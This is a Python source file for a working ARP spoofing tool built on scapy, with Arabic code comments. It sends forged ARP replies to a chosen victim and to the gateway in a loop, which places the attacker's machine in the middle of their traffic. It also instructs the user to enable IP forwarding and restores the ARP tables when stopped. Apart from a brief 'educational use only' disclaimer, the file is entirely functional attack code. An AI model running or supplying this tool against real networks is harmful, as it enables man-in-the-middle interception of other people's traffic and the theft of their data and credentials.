#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ARP Spoofer Tool
================
A professional ARP Spoofing tool for educational and ethical penetration testing.

⚠️  DISCLAIMER: For educational/authorized testing purposes only.
"""

import argparse
import sys
import time
import signal
from scapy.all import ARP, Ether, srp, sendp, get_if_hwaddr, conf
import logging

logging.basicConfig(
    level=logging.INFO,
    format="[%(asctime)s] [%(levelname)s] %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger(__name__)
conf.verbose = False

BANNER = r"""
    ___    ____  ____     _____                     __          
   /   |  / __ \/ __ \   / ___/____  ____  ____  / /____  _____
  / /| | / /_/ / /_/ /   \__ \/ __ \/ __ \/ __ \/ __/ _ \/ ___/
 / ___ |/ _, _/ ____/   ___/ / /_/ / /_/ / /_/ / /_/  __/ /    
/_/  |_/_/ |_/_/       /____/ .___/\____/\____/\__/\___/_/     
                           /_/                                  
        ARP Spoofing Tool - Educational Use Only
"""

def get_arguments():
    parser = argparse.ArgumentParser(description="ARP Spoofing Tool")
    parser.add_argument("-t", "--target", dest="target_ip", required=True)
    parser.add_argument("-r", "--router", dest="gateway_ip", required=True)
    parser.add_argument("-i", "--interface", dest="interface", default=None)
    parser.add_argument("-d", "--delay", dest="delay", type=float, default=2.0)
    return parser.parse_args()

def get_mac(ip):
    arp_request = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    packet = broadcast / arp_request
    answered = srp(packet, timeout=1, verbose=False)[0]
    if answered:
        return answered[0][1].hwsrc
    return None

def spoof(target_ip, spoof_ip, target_mac, attacker_mac):
    # نرسل الحزمة كاملة (Ether + ARP) عشان نتجنب التحذيرات
    ether_layer = Ether(src=attacker_mac, dst=target_mac)
    arp_layer = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip, hwsrc=attacker_mac)
    packet = ether_layer / arp_layer
    sendp(packet, verbose=False)

def restore(target_ip, spoof_ip, target_mac, spoof_mac):
    """
    نرسل ARP Reply صحيح للضحية، ونخلي الـ Source MAC بالـ Ether والـ ARP
    هو الماك الحقيقي (للراوتر أو الضحية) عشان الويندوز يقبله فوراً.
    """
    ether_layer = Ether(src=spoof_mac, dst=target_mac)
    arp_layer = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip, hwsrc=spoof_mac)
    packet = ether_layer / arp_layer
    # نرسل 10 حزم، بفاصل 1.5 ثانية (المجموع 15 ثانية)
    sendp(packet, verbose=False, count=10, inter=1.5)

def main():
    print(BANNER)
    args = get_arguments()
    target_ip = args.target_ip
    gateway_ip = args.gateway_ip
    delay = args.delay

    if args.interface:
        conf.iface = args.interface

    attacker_mac = get_if_hwaddr(conf.iface)
    log.info(f"Attacker MAC: {attacker_mac}")

    target_mac = get_mac(target_ip)
    gateway_mac = get_mac(gateway_ip)

    if not target_mac or not gateway_mac:
        log.error("Could not resolve MAC addresses. Check connectivity.")
        sys.exit(1)

    log.info(f"Target MAC  : {target_mac}")
    log.info(f"Gateway MAC : {gateway_mac}")
    log.warning("Ensure IP forwarding is enabled: echo 1 > /proc/sys/net/ipv4/ip_forward")

    sent = 0
    try:
        while True:
            # نرسل الحزم المزيفة (بماك المهاجم)
            spoof(target_ip, gateway_ip, target_mac, attacker_mac)
            spoof(gateway_ip, target_ip, gateway_mac, attacker_mac)
            sent += 2
            log.info(f"[+] Packets sent: {sent}")
            time.sleep(delay)

    except KeyboardInterrupt:
        log.info("Ctrl+C detected! Fixing ARP tables...")
        log.info("This will take about 15 seconds. Please wait...")
        
        # استعادة الراوتر (نعطي الضحية ماك الراوتر الحقيقي)
        restore(target_ip, gateway_ip, target_mac, gateway_mac)
        # استعادة الضحية (نعطي الراوتر ماك الضحية الحقيقي)
        restore(gateway_ip, target_ip, gateway_mac, target_mac)
        
        log.info("Done! ARP tables should be restored.")
        sys.exit(0)

if __name__ == "__main__":
    main()
